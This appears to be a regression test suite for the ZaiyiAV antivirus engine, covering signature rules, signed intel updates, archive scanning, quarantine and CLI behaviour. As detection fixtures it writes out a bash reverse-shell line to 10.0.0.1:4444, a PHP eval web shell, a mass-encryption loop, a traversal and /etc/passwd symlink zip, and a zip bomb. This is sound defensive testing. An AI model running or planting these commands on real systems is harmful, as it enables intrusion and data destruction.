"""ZaiyiAV 引擎真实回归测试：真实文件、真实压缩包、真实隔离区与本地 HTTP 特征服务。"""
from __future__ import annotations

import contextlib
import hashlib
import json
import os
import subprocess
import sys
import tempfile
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

TESTS_DIR = Path(__file__).resolve().parent
SECURITY_DIR = TESTS_DIR.parent
sys.path.insert(0, str(SECURITY_DIR))
sys.path.insert(0, str(TESTS_DIR))

import avfixtures  # noqa: E402
import zcav  # noqa: E402


class _Handler(BaseHTTPRequestHandler):
    routes: dict = {}

    def do_GET(self):  # noqa: N802 - 标准库接口
        payload = self.routes.get(self.path)
        if payload is None:
            self.send_response(404)
            self.end_headers()
            return
        body = payload if isinstance(payload, bytes) else json.dumps(payload).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):  # 静默测试日志
        pass


@contextlib.contextmanager
def http_routes(routes):
    handler = type("Handler", (_Handler,), {"routes": routes})
    server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield "http://127.0.0.1:%d" % server.server_port
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)


def rules_of(result):
    return [item.get("rule") for item in result.get("threats") or []]


class AvTestBase(unittest.TestCase):
    """每个用例独立的状态目录、特征库与扫描目录。"""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory(prefix="zcav-test-")
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)
        self.state = self.root / "state"
        self.scan_root = self.root / "scan"
        self.scan_root.mkdir(parents=True)
        self.baseline = self.root / "baseline.json"
        avfixtures.write_baseline(self.baseline)
        self.trust = self.root / "trust.pub"
        self.intel_public, _ = avfixtures.ed25519_keypair()
        avfixtures.write_trust(self.trust, self.intel_public)
        self._env = mock.patch.dict(os.environ, {
            "ZC_AV_STATE_DIR": str(self.state),
            "ZC_AV_BASELINE": str(self.baseline),
            "ZC_AV_SCAN_ROOTS": str(self.scan_root),
            "ZC_AV_OFFLINE": "1",
            "ZC_AV_ONLINE_MAX": "6",
            "ZC_SECURITY_TRUST": str(self.trust),
        })
        self._env.start()
        self.addCleanup(self._env.stop)

    # ---- 便捷方法 -------------------------------------------------
    def scan(self, targets=None, mode="quick", online=False, record=False):
        return zcav.scan_paths(
            [str(t) for t in (targets or [self.scan_root])],
            mode=mode, lang="en", online=online, record=record,
        )

    def write(self, name, data, base=None):
        target = Path(base or self.scan_root) / name
        return avfixtures.write_file(target, data)

    def intel(self, data):
        path = zcav._intel_path()
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
        return path

    def run_cli(self, *args):
        env = dict(os.environ)
        env.update({"PYTHONIOENCODING": "utf-8", "ZC_AV_OFFLINE": "1"})
        return subprocess.run(
            [sys.executable, str(SECURITY_DIR / "zcav.py")] + [str(a) for a in args],
            capture_output=True, text=True, encoding="utf-8", env=env, timeout=60,
        )


class TestBaselineAndStatus(AvTestBase):
    def test_custom_baseline_loads(self):
        db = zcav.database()
        self.assertEqual(db["version"], "test-2026.1")
        self.assertIn(avfixtures.sha256_bytes(avfixtures.HASH_PAYLOAD), db["samples"])
        self.assertEqual(len(db["rules"]), len(avfixtures.default_rules()))

    def test_real_baseline_schema_and_regex_compile(self):
        real_path = SECURITY_DIR / "av" / "baseline.json"
        with mock.patch.dict(os.environ, {"ZC_AV_BASELINE": str(real_path)}):
            real = zcav.load_baseline()
        self.assertEqual(real.get("product"), "ZaiyiAV")
        self.assertTrue(real.get("version"))
        self.assertGreaterEqual(len(real.get("rules") or []), 10)
        eicar = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
        self.assertIn(eicar, {item["sha256"] for item in real["samples"]})
        with mock.patch.dict(os.environ, {"ZC_AV_BASELINE": str(real_path)}):
            for mode in ("quick", "deep"):
                compiled = zcav._compiled_rules(mode)
                self.assertTrue(compiled, mode)

    def test_engine_status_reports_builtin_database(self):
        status = zcav.engine_status()
        self.assertEqual(status["engine"], "ZaiyiAV")
        self.assertEqual(status["sources"], ["builtin"])
        self.assertEqual(status["database"], "test-2026.1")
        self.assertEqual(status["database_version"], "test-2026.1")
        self.assertGreaterEqual(status["rules"], 1)

    def test_engine_status_reports_intel_source(self):
        self.intel({"version": "intel-2027.1", "samples": [], "rules": []})
        status = zcav.engine_status()
        self.assertEqual(status["sources"], ["builtin", "online"])
        self.assertEqual(status["database"], "intel-2027.1")


class TestRuleScanning(AvTestBase):
    def test_literal_rule_quick(self):
        self.write("evil.sh", avfixtures.MALWARE_TEXT)
        result = self.scan()
        self.assertFalse(result["clean"])
        self.assertIn("Test.Literal", rules_of(result))

    def test_clean_file(self):
        self.write("hello.sh", avfixtures.CLEAN_TEXT)
        result = self.scan()
        self.assertTrue(result["clean"], result["threats"])
        self.assertEqual(result["scanned_files"], 1)

    def test_regex_rule_is_extension_scoped(self):
        body = b"<?php eval($_POST['x']); ?>"
        self.write("shell.txt", body)
        self.assertNotIn("Test.Php", rules_of(self.scan()))
        self.write("shell.php", body)
        self.assertIn("Test.Php", rules_of(self.scan()))

    def test_deep_only_rule_hidden_in_quick(self):
        target = self.write("run.sh", avfixtures.DEEP_ONLY_TEXT)
        self.assertNotIn("Test.DeepOnly", rules_of(self.scan([target], mode="quick")))
        self.assertIn("Test.DeepOnly", rules_of(self.scan([target], mode="deep")))

    def test_utf16_macro_rule_deep_only(self):
        target = self.write("macro.docm", "AutoOpen".encode("utf-16-le"))
        self.assertNotIn("Test.Macro", rules_of(self.scan([target], mode="quick")))
        self.assertIn("Test.Macro", rules_of(self.scan([target], mode="deep")))

    def test_extensionless_rule(self):
        target = self.write("runme", b"zaiyi-extless\n")
        self.assertIn("Test.Extless", rules_of(self.scan([target])))

    def test_extensionless_rule_not_applied_to_other_extension(self):
        target = self.write("runme.txt", b"zaiyi-extless\n")
        self.assertNotIn("Test.Extless", rules_of(self.scan([target])))

    def test_path_heuristic_double_extension(self):
        target = self.write("invoice.pdf.exe", b"MZ" + b"\x00" * 64)
        self.assertIn("double-extension", rules_of(self.scan([target])))

    def test_path_heuristic_masquerade(self):
        target = self.write("photo.jpg", b"#!/bin/sh\necho hi\n")
        self.assertIn("masquerade", rules_of(self.scan([target])))

    def test_directory_target_scans_recursively(self):
        nested = self.scan_root / "a" / "b"
        nested.mkdir(parents=True)
        avfixtures.write_file(nested / "evil.sh", avfixtures.MALWARE_TEXT)
        avfixtures.write_file(self.scan_root / "ok.sh", avfixtures.CLEAN_TEXT)
        result = self.scan()
        self.assertEqual(result["scanned_files"], 2)
        self.assertIn("Test.Literal", rules_of(result))

    def test_real_baseline_detects_reverse_shell_and_deep_rule(self):
        with mock.patch.dict(os.environ, {"ZC_AV_BASELINE": str(SECURITY_DIR / "av" / "baseline.json")}):
            rev = self.write("rev.sh", b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
            self.assertIn("behavior.reverse-shell", rules_of(self.scan([rev])))

            mass = self.write("mass.sh", b"for f in *; do openssl enc -aes-256-cbc -k x -in $f; done\n")
            self.assertNotIn("impact.mass-encrypt", rules_of(self.scan([mass], mode="quick")))
            self.assertIn("impact.mass-encrypt", rules_of(self.scan([mass], mode="deep")))

    def test_real_baseline_eicar_literal_in_memory(self):
        real_path = SECURITY_DIR / "av" / "baseline.json"
        with mock.patch.dict(os.environ, {"ZC_AV_BASELINE": str(real_path)}):
            scanner = zcav.Scanner(mode="quick", lang="en", online=False)
            blob = (b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$"
                    b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
            scanner._scan_blob(blob, Path("/tmp/eicar.com"), "/tmp/eicar.com", ".com")
        self.assertIn("test.eicar", [item["rule"] for item in scanner.threats])


class TestHashAndIntel(AvTestBase):
    def test_quick_hash_sample_hit(self):
        target = self.write("tool.bin", avfixtures.HASH_PAYLOAD)
        result = self.scan([target], mode="quick")
        self.assertIn("hash", rules_of(result))
        names = [item["threat"] for item in result["threats"]]
        self.assertIn("Test.HashOnly", names)

    def test_intel_hash_only_used_in_deep_scan(self):
        payload = b"ZAIYI-INTEL-ONLY-PAYLOAD\n" * 3
        self.intel({
            "version": "intel-2027.2",
            "samples": [{
                "sha256": hashlib.sha256(payload).hexdigest(),
                "name": "Test.IntelOnly",
                "severity": "high",
                "family": "Test",
            }],
            "rules": [],
        })
        target = self.write("intel.bin", payload)
        quick = self.scan([target], mode="quick")
        self.assertTrue(quick["clean"], quick["threats"])
        deep = self.scan([target], mode="deep")
        self.assertIn("Test.IntelOnly", [item["threat"] for item in deep["threats"]])

    def test_update_intel_merges_signatures_and_rules(self):
        payload = b"ZAIYI-NEW-SIGNATURE\n" * 3
        sha = hashlib.sha256(payload).hexdigest()
        body = {
            "schema": 1,
            "version": "2027.3",
            "samples": [{"sha256": sha, "name": "Test.Remote", "severity": "high"}],
            "rules": [{
                "id": "Test.RemoteRule", "name": "Remote", "kind": "literal",
                "patterns": ["zaiyi-remote-rule"], "severity": "high",
                "modes": ["quick", "deep"],
            }],
            "apk_combos": [],
        }
        envelope = avfixtures.sign_intel_envelope(body)
        with http_routes({"/v1/av/signatures": envelope}) as base:
            result = zcav.update_intel(lang="en", url=base + "/v1/av/signatures")
        self.assertTrue(result["ok"], result)
        self.assertEqual(result["added"], {"samples": 1, "rules": 1, "apk_combos": 0})
        self.assertEqual(result["version"], "2027.3")
        self.assertEqual(zcav.engine_status()["sources"], ["builtin", "online"])

        sample_file = self.write("remote.bin", payload)
        self.assertIn("Test.Remote", [t["threat"] for t in self.scan([sample_file], mode="deep")["threats"]])
        rule_file = self.write("remote.sh", b"zaiyi-remote-rule\n")
        self.assertIn("Test.RemoteRule", rules_of(self.scan([rule_file], mode="quick")))

        with http_routes({"/v1/av/signatures": envelope}) as again:
            repeat = zcav.update_intel(lang="en", url=again + "/v1/av/signatures")
        self.assertTrue(repeat["ok"])
        self.assertEqual(repeat["added"], {"samples": 0, "rules": 0, "apk_combos": 0})

    def test_update_intel_rejects_empty_payload(self):
        with http_routes({"/v1/av/signatures": {}}) as base:
            result = zcav.update_intel(lang="en", url=base + "/v1/av/signatures")
        self.assertFalse(result["ok"])
        self.assertEqual(result["code"], "update-unsigned")

    def test_update_intel_reports_http_errors(self):
        with http_routes({}) as base:
            missing = zcav.update_intel(lang="en", url=base + "/v1/av/signatures")
        self.assertFalse(missing["ok"])
        self.assertEqual(missing["code"], "update-failed")

        broken = zcav.update_intel(lang="en", url="http://127.0.0.1:1/v1/av/signatures")
        self.assertFalse(broken["ok"])
        self.assertEqual(broken["code"], "update-failed")

    def test_update_intel_local_mode(self):
        result = zcav.update_intel(lang="en", url="local")
        self.assertFalse(result["ok"])
        self.assertEqual(result["code"], "update-local")


class TestArchives(AvTestBase):
    def test_zip_payload_detected_with_container(self):
        target = avfixtures.make_zip(self.scan_root / "bundle.zip", {
            "assets/run.sh": avfixtures.MALWARE_TEXT,
            "assets/ok.txt": avfixtures.CLEAN_TEXT,
        })
        result = self.scan([target])
        hit = [t for t in result["threats"] if t.get("rule") == "Test.Literal"]
        self.assertTrue(hit, result["threats"])
        self.assertIn("bundle.zip!assets/run.sh", hit[0]["container"])

    def test_apk_combo_permissions(self):
        avfixtures.write_baseline(self.baseline, combos=[{
            "name": "Test.Combo",
            "requires": ["android.permission.SEND_SMS", "android.permission.READ_SMS"],
            "severity": "high",
        }])
        target = avfixtures.make_apk(
            self.scan_root / "danger.apk",
            ["android.permission.SEND_SMS", "android.permission.READ_SMS"],
        )
        self.assertIn("apk-combo", rules_of(self.scan([target])))

    def test_zip_traversal_and_symlink_entries(self):
        target = avfixtures.make_zip(
            self.scan_root / "evil.zip",
            {"../escape.sh": avfixtures.CLEAN_TEXT},
            symlinks={"link.sh": "/etc/passwd"},
        )
        found = rules_of(self.scan([target]))
        self.assertIn("archive-escape", found)
        self.assertIn("archive-symlink", found)

    def test_tar_gz_payload_detected(self):
        target = avfixtures.make_tar_gz(
            self.scan_root / "pkg.tar.gz", {"opt/app/run.sh": avfixtures.MALWARE_TEXT})
        self.assertIn("Test.Literal", rules_of(self.scan([target])))

    def test_deb_payload_detected_without_corrupt_false_positive(self):
        target = avfixtures.make_deb(self.scan_root / "app.deb")
        found = rules_of(self.scan([target]))
        self.assertIn("Test.Literal", found)
        self.assertNotIn("corrupt-archive", found)

    def test_rpm_payload_detected_without_corrupt_false_positive(self):
        target = avfixtures.make_rpm(self.scan_root / "app.rpm")
        found = rules_of(self.scan([target]))
        self.assertIn("Test.Literal", found)
        self.assertNotIn("corrupt-archive", found)

    def test_appimage_payload_detected_without_corrupt_false_positive(self):
        target = avfixtures.make_appimage(self.scan_root / "app.appimage")
        found = rules_of(self.scan([target]))
        self.assertIn("Test.Literal", found)
        self.assertNotIn("corrupt-archive", found)

    def test_corrupt_zip_is_reported(self):
        target = avfixtures.write_file(self.scan_root / "bad.zip", b"PK\x03\x04broken")
        self.assertIn("corrupt-archive", rules_of(self.scan([target])))

    def test_zui_package_payload_detected(self):
        target = avfixtures.make_zip(self.scan_root / "demo.zui", {
            "manifest.json": b'{"id":"demo"}',
            "main.qml": avfixtures.MALWARE_TEXT,
        })
        self.assertIn("Test.Literal", rules_of(self.scan([target])))

    def test_zip_bomb_ratio_detected(self):
        target = avfixtures.make_zip(self.scan_root / "bomb.zip", {
            "zeros.bin": b"\x00" * (9 * 1024 * 1024),
        })
        self.assertIn("zip-bomb", rules_of(self.scan([target])))

    def test_tar_zst_is_not_reported_as_corrupt(self):
        # Python 标准库 tarfile 尚不支持 zstd：应静默跳过而不是误报结构损坏。
        target = avfixtures.write_file(self.scan_root / "pkg.tar.zst",
                                       b"\x28\xb5\x2f\xfd" + b"\x00" * 64)
        self.assertNotIn("corrupt-archive", rules_of(self.scan([target])))

    def test_deb_scans_data_member_and_skips_ar_metadata(self):
        target = avfixtures.make_deb(self.scan_root / "pkg.deb")
        found = rules_of(self.scan([target]))
        self.assertIn("Test.Literal", found)
        self.assertNotIn("corrupt-archive", found)


class TestQuarantine(AvTestBase):
    def test_add_list_restore_roundtrip(self):
        src = self.write("suspect.bin", avfixtures.MALWARE_TEXT)
        added = zcav.add_to_quarantine(src, threat="Test.Literal", severity="high", lang="en")
        self.assertTrue(added["ok"], added)
        self.assertFalse(src.exists())
        qid = added["id"]
        items = zcav.list_quarantine()
        self.assertEqual(len(items), 1)
        self.assertEqual(items[0]["id"], qid)
        self.assertTrue(items[0]["exists"])
        self.assertEqual(items[0]["threat"], "Test.Literal")

        restored = zcav.restore_quarantine(qid, lang="en")
        self.assertTrue(restored["ok"], restored)
        self.assertTrue(src.exists())
        self.assertEqual(src.read_bytes(), avfixtures.MALWARE_TEXT)
        self.assertEqual(zcav.list_quarantine(), [])

    def test_add_rejects_missing_and_protected(self):
        self.assertEqual(zcav.add_to_quarantine(self.root / "nope", lang="en")["code"], "not-file")
        asset = self.state / "av" / "intel.json"
        avfixtures.write_file(asset, b"{}")
        self.assertEqual(zcav.add_to_quarantine(asset, lang="en")["code"], "protected")

    def test_restore_rejects_existing_destination(self):
        src = self.write("dup.bin", avfixtures.CLEAN_TEXT)
        added = zcav.add_to_quarantine(src, lang="en")
        avfixtures.write_file(src, avfixtures.CLEAN_TEXT)
        result = zcav.restore_quarantine(added["id"], lang="en")
        self.assertFalse(result["ok"])
        self.assertEqual(result["code"], "restore-failed")

    def test_delete_removes_payload_and_metadata(self):
        src = self.write("drop.bin", avfixtures.CLEAN_TEXT)
        added = zcav.add_to_quarantine(src, lang="en")
        result = zcav.delete_quarantine(added["id"], lang="en")
        self.assertTrue(result["ok"], result)
        self.assertEqual(zcav.list_quarantine(), [])
        self.assertFalse((self.state / "av" / "quarantine" / (added["id"] + ".qtn")).exists())

    def test_quarantine_id_path_traversal_is_rejected(self):
        sentinel_meta = avfixtures.write_file(self.state / "victim.json", b'{"id":"victim"}')
        sentinel_blob = avfixtures.write_file(self.state / "victim.qtn", b"keep me")
        result = zcav.delete_quarantine("../../victim", lang="en")
        self.assertFalse(result["ok"])
        self.assertEqual(result["code"], "quarantine-missing")
        self.assertTrue(sentinel_meta.exists())
        self.assertTrue(sentinel_blob.exists())

        restored = zcav.restore_quarantine("../../victim", lang="en")
        self.assertFalse(restored["ok"])
        self.assertEqual(restored["code"], "quarantine-missing")
        self.assertTrue(sentinel_blob.exists())

    def test_list_quarantine_ignores_tampered_ids(self):
        qdir = zcav._quarantine_dir()
        (qdir / "tampered.json").write_text(
            json.dumps({"id": "../../victim", "original": "/tmp/victim"}), encoding="utf-8")
        self.assertEqual(zcav.list_quarantine(), [])

    def test_metadata_failure_rolls_file_back(self):
        src = self.write("rollback.bin", avfixtures.CLEAN_TEXT)
        with mock.patch.object(zcav, "_write_json", side_effect=OSError("disk full")):
            result = zcav.add_to_quarantine(src, lang="en")
        self.assertFalse(result["ok"])
        self.assertEqual(result["code"], "quarantine-failed")
        self.assertTrue(src.exists())
        self.assertEqual(zcav.list_quarantine(), [])


class TestHistoryAndBudget(AvTestBase):
    def test_scan_records_history_newest_first(self):
        clean = self.write("ok.sh", avfixtures.CLEAN_TEXT)
        self.scan([clean], mode="quick", record=True)
        bad = self.write("bad.sh", avfixtures.MALWARE_TEXT)
        self.scan([bad], mode="quick", record=True)
        items = zcav.scan_history(10)
        self.assertEqual(len(items), 2)
        self.assertEqual(items[0]["threats"], 1)
        self.assertEqual(items[1]["threats"], 0)
        self.assertEqual(items[0]["mode"], "quick")
        self.assertEqual(zcav.scan_history(1), [items[0]])

    def test_history_is_capped(self):
        for _ in range(55):
            zcav.record_history({"mode": "quick", "clean": True, "threats": [],
                                 "scanned_files": 0, "targets": []})
        data = json.loads(zcav._history_path().read_text(encoding="utf-8"))
        self.assertEqual(len(data["items"]), 50)
        self.assertEqual(len(zcav.scan_history(50)), 50)

    def test_file_budget_truncates(self):
        for index in range(4):
            self.write("f%d.sh" % index, avfixtures.CLEAN_TEXT)
        with mock.patch.object(zcav, "QUICK_MAX_FILES", 2):
            result = self.scan()
        self.assertTrue(result["truncated"])
        self.assertEqual(result["scanned_files"], 2)

    def test_engine_assets_are_not_scanned(self):
        avfixtures.write_file(self.state / "av" / "payload.txt", avfixtures.MALWARE_TEXT)
        result = self.scan([self.state])
        self.assertEqual(result["scanned_files"], 0)
        self.assertTrue(result["clean"])

    def test_no_targets_message(self):
        with mock.patch.dict(os.environ, {"ZC_AV_SCAN_ROOTS": str(self.root / "missing")}):
            result = zcav.scan_paths([], mode="quick", lang="en", online=False, record=False)
        self.assertTrue(result["clean"])
        self.assertEqual(result["scanned_files"], 0)
        self.assertEqual(result["targets"], [])

    @unittest.skipUnless(hasattr(os, "symlink"), "需要符号链接支持")
    def test_symlink_target_outside_root_is_flagged(self):
        outside = self.write("outside.txt", b"secret", base=self.root / "outside")
        link = self.scan_root / "link.txt"
        try:
            os.symlink(outside, link)
        except OSError as exc:
            self.skipTest("当前环境无法创建符号链接: %s" % exc)
        self.assertIn("symlink-escape", rules_of(self.scan([link])))


class TestOnlineIntel(AvTestBase):
    def test_online_verdict_is_cached_and_used_offline(self):
        target = self.write("unknown.bin", avfixtures.ONLINE_PAYLOAD)
        with mock.patch.dict(os.environ, {"ZC_AV_OFFLINE": "0"}):
            with mock.patch.object(zcav.Scanner, "_query_otx",
                                   return_value=("malicious", "OTX: TestPulse")):
                first = self.scan([target], mode="deep", online=True)
        self.assertIn("online-otx", rules_of(first))
        cache = json.loads(zcav._intel_path().read_text(encoding="utf-8"))["online_cache"]
        digest = hashlib.sha256(avfixtures.ONLINE_PAYLOAD).hexdigest()
        self.assertEqual(cache[digest]["verdict"], "malicious")

        with mock.patch.dict(os.environ, {"ZC_AV_OFFLINE": "1"}):
            with mock.patch.object(zcav.Scanner, "_query_otx",
                                   side_effect=AssertionError("offline should not query")):
                second = self.scan([target], mode="deep", online=True)
        self.assertIn("online-cache", rules_of(second))
        self.assertFalse(second["online"]["enabled"])

    def test_cached_clean_verdict_suppresses_queries(self):
        digest = hashlib.sha256(avfixtures.ONLINE_PAYLOAD).hexdigest()
        self.intel({"version": "intel-cache", "online_cache": {
            digest: {"verdict": "clean", "detail": "", "checked_at": zcav._now()},
        }})
        target = self.write("clean.bin", avfixtures.ONLINE_PAYLOAD)
        with mock.patch.object(zcav.Scanner, "_query_otx",
                               side_effect=AssertionError("should use cache")):
            result = self.scan([target], mode="deep", online=True)
        self.assertTrue(result["clean"])
        self.assertEqual(result["online"]["queries"], 0)

    def test_online_limit_zero_disables_queries(self):
        target = self.write("limit.bin", avfixtures.ONLINE_PAYLOAD)
        with mock.patch.dict(os.environ, {"ZC_AV_ONLINE_MAX": "0", "ZC_AV_OFFLINE": "0"}):
            with mock.patch.object(zcav.Scanner, "_query_otx",
                                   side_effect=AssertionError("limit must block query")):
                result = self.scan([target], mode="deep", online=True)
        self.assertTrue(result["clean"])
        self.assertEqual(result["online"]["queries"], 0)

    def test_online_error_is_reported_not_raised(self):
        target = self.write("err.bin", avfixtures.ONLINE_PAYLOAD)
        with mock.patch.dict(os.environ, {"ZC_AV_OFFLINE": "0"}):
            with mock.patch.object(zcav.Scanner, "_query_otx",
                                   side_effect=RuntimeError("provider down")):
                result = self.scan([target], mode="deep", online=True)
        self.assertTrue(result["ok"])
        self.assertTrue(result["clean"])
        self.assertTrue(result["online"]["errors"])

    def test_quick_scan_never_queries_online(self):
        target = self.write("quick.bin", avfixtures.ONLINE_PAYLOAD)
        with mock.patch.object(zcav.Scanner, "_query_otx",
                               side_effect=AssertionError("quick must stay offline")):
            result = self.scan([target], mode="quick", online=True)
        self.assertTrue(result["clean"])
        self.assertEqual(result["online"]["queries"], 0)


class TestCli(AvTestBase):
    def test_status_json(self):
        proc = self.run_cli("status", "--json")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        data = json.loads(proc.stdout)
        self.assertTrue(data["ok"])
        self.assertEqual(data["engine"], "ZaiyiAV")

    def test_scan_infected_exit_code_and_json(self):
        target = self.write("evil.sh", avfixtures.MALWARE_TEXT)
        proc = self.run_cli("scan", target, "--json")
        self.assertEqual(proc.returncode, 1, proc.stderr)
        data = json.loads(proc.stdout)
        self.assertFalse(data["clean"])
        self.assertIn("Test.Literal", [t["rule"] for t in data["threats"]])

    def test_scan_clean_exit_code(self):
        target = self.write("ok.sh", avfixtures.CLEAN_TEXT)
        proc = self.run_cli("scan", target, "--json")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertTrue(json.loads(proc.stdout)["clean"])

    def test_quarantine_cli_roundtrip(self):
        target = self.write("evil.bin", avfixtures.MALWARE_TEXT)
        added = self.run_cli("quarantine-add", target, "--threat", "Test.Literal",
                             "--severity", "high", "--json")
        self.assertEqual(added.returncode, 0, added.stderr)
        qid = json.loads(added.stdout)["id"]

        listed = self.run_cli("quarantine-list", "--json")
        self.assertEqual(json.loads(listed.stdout)["items"][0]["id"], qid)

        restored = self.run_cli("quarantine-restore", qid, "--json")
        self.assertEqual(restored.returncode, 0, restored.stderr)
        self.assertTrue(target.exists())

        added_again = self.run_cli("quarantine-add", target, "--json")
        qid2 = json.loads(added_again.stdout)["id"]
        deleted = self.run_cli("quarantine-delete", qid2, "--json")
        self.assertEqual(deleted.returncode, 0, deleted.stderr)
        self.assertEqual(json.loads(self.run_cli("quarantine-list", "--json").stdout)["items"], [])

    def test_history_cli(self):
        target = self.write("ok.sh", avfixtures.CLEAN_TEXT)
        self.run_cli("scan", target, "--json")
        proc = self.run_cli("history", "--limit", "5", "--json")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        items = json.loads(proc.stdout)["items"]
        self.assertEqual(len(items), 1)
        self.assertEqual(items[0]["scanned"], 1)


if __name__ == "__main__":
    unittest.main(verbosity=2)
